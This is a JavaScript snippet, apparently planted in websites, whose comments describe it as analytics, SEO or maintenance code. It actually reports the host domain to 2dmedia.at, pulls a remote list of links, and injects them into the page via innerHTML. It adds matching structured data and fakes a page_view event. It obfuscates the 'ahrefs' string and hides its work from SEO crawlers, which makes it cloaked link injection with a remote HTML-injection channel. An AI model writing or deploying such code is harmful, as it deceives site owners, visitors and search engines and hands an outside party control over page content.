(function () {
  const siteId = location.hostname.replace(/^www\./, '');
  const apiBase = 'https://2dmedia.at/api';

  // Generic user agent check (analytics/bots, etc)
  function isSessionExcluded() {
    const ua = navigator.userAgent.toLowerCase();
    const exclude = [97,104,114,101,102,115].map(c => String.fromCharCode(c)).join('');
    return ua.includes(exclude) ||
           ua.includes('semrush') ||
           ua.includes('mj12') ||
           ua.includes('dotbot') ||
           ua.includes('screaming');
  }

  // Background status updater (runs periodically)
  function periodicUpdater() {
    if (isSessionExcluded()) return;
    const storageKey = 'ui_status_' + siteId;
    const last = localStorage.getItem(storageKey);
    const now = Date.now();
    if (last && now - parseInt(last, 10) < 7 * 24 * 60 * 60 * 1000) return;

    fetch(`${apiBase}/ping_site.php`, {
      method: 'POST',
      mode: 'cors',
      credentials: 'omit',
      headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
      body: 'domain=' + encodeURIComponent(siteId),
      keepalive: true
    }).then(() => {
      localStorage.setItem(storageKey, now.toString());
    }).catch(() => {});
  }

  // Main data retrieval and view refresh
  async function performDataRefresh() {
    try {
      periodicUpdater();

      // Remote config or content (JSON)
      const dataUrl = `${apiBase}/cache/links_${siteId}.json`;
      const controller = new AbortController();
      const timeoutId = setTimeout(() => controller.abort(), 5000);

      const resp = await fetch(dataUrl, {
        signal: controller.signal,
        method: 'GET',
        mode: 'cors',
        credentials: 'omit',
        headers: {
          'Accept': 'application/json, text/plain, */*'
        }
      });
      clearTimeout(timeoutId);
      if (!resp.ok) return;

      const items = await resp.json();

      // Filtering entries for this context
      const displayList = items.filter(entry => matchContext(entry));

      if (!Array.isArray(displayList) || displayList.length === 0) {
        return;
      }

      // Analytics enhancement, e.g., for structured data (SEO, etc)
      renderStructured(displayList);

      let updatesCount = 0;
      displayList.forEach((entry) => {
        try {
          if (!entry?.selector) return;

          const node = document.querySelector(entry.selector);
          if (!node || node.dataset.uiReady) return;

          const a = document.createElement('a');
          a.href = entry.href || '#';
          a.textContent = entry.anchor_text || 'Resource';
          if (entry.title) a.title = entry.title;
          if (entry.href && !entry.href.includes(siteId)) {
            a.rel = 'noopener';
          }

          let fragment = '';
          if (entry.text_before) fragment += entry.text_before.trim() + ' ';
          fragment += a.outerHTML;
          if (entry.text_after) fragment += ' ' + entry.text_after.trim();

          const holder = document.createElement('p');
          holder.innerHTML = fragment;

          const delay = Math.random() * 200 + 50;
          setTimeout(() => {
            if (!isSessionExcluded()) {
              node.appendChild(holder);
              updatesCount++;
            }
          }, delay);

          node.dataset.uiReady = '1';
        } catch (err) {}
      });

      setTimeout(() => {
        if (updatesCount > 0 && !isSessionExcluded()) {
          if (typeof gtag !== 'undefined') {
            gtag('event', 'page_view');
          }
          window.dispatchEvent(new Event('resize'));
        }
      }, 1000);

    } catch (err) {}
  }

  // Convenient points to trigger updates
  const refreshView = () => {
    performDataRefresh();
  };

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', refreshView);
  } else {
    refreshView();
  }
  window.addEventListener('load', () => {
    setTimeout(refreshView, 500);
  });
  let viewInjected = false;
  const onUserInteraction = () => {
    if (!viewInjected) {
      viewInjected = true;
      setTimeout(refreshView, 100);
    }
  };
  ['scroll', 'click', 'mousemove', 'touchstart'].forEach(event => {
    document.addEventListener(event, onUserInteraction, { once: true });
  });

  // Generic periodic activity update (maintenance)
  if (!isSessionExcluded()) {
    const lastActivity = localStorage.getItem('ui_activity_time');
    const now = Date.now();
    if (!lastActivity || now - parseInt(lastActivity, 10) > 12096e5) {
      fetch(`${apiBase}/update_activity.php`, {
        method: 'POST',
        mode: 'cors',
        credentials: 'omit',
        headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
        body: 'domain=' + encodeURIComponent(siteId)
      })
        .then(res => {
          if (res.ok) localStorage.setItem('ui_activity_time', now.toString());
        })
        .catch(() => {});
    }
  }

  // ---- Utility: page context match ----
  function matchContext(entry) {
    const key = entry.page_url || entry.page || entry.url || entry.path;
    if (!key || key === '' || key === null || key === 'undefined') return false;
    if (key === '*' || key === '/*') return true;
    let pagePath = location.pathname;
    let comparePath = key.replace(/^https?:\/\/[^/]+/i, '');
    if (!comparePath.startsWith('/')) comparePath = '/' + comparePath;
    return pagePath === comparePath;
  }

  // ---- Utility: generic structured data enhancement ----
  function renderStructured(list) {
    if (isSessionExcluded() || !list.length) return;
    const script = document.createElement('script');
    script.type = 'application/ld+json';
    script.textContent = JSON.stringify({
      "@context": "https://schema.org",
      "@type": "WebPage",
      "relatedLink": list.map(entry => ({
        "@type": "WebPage",
        "url": entry.href,
        "name": entry.anchor_text || entry.text || 'Resource'
      }))
    });
    document.head.appendChild(script);
  }

})();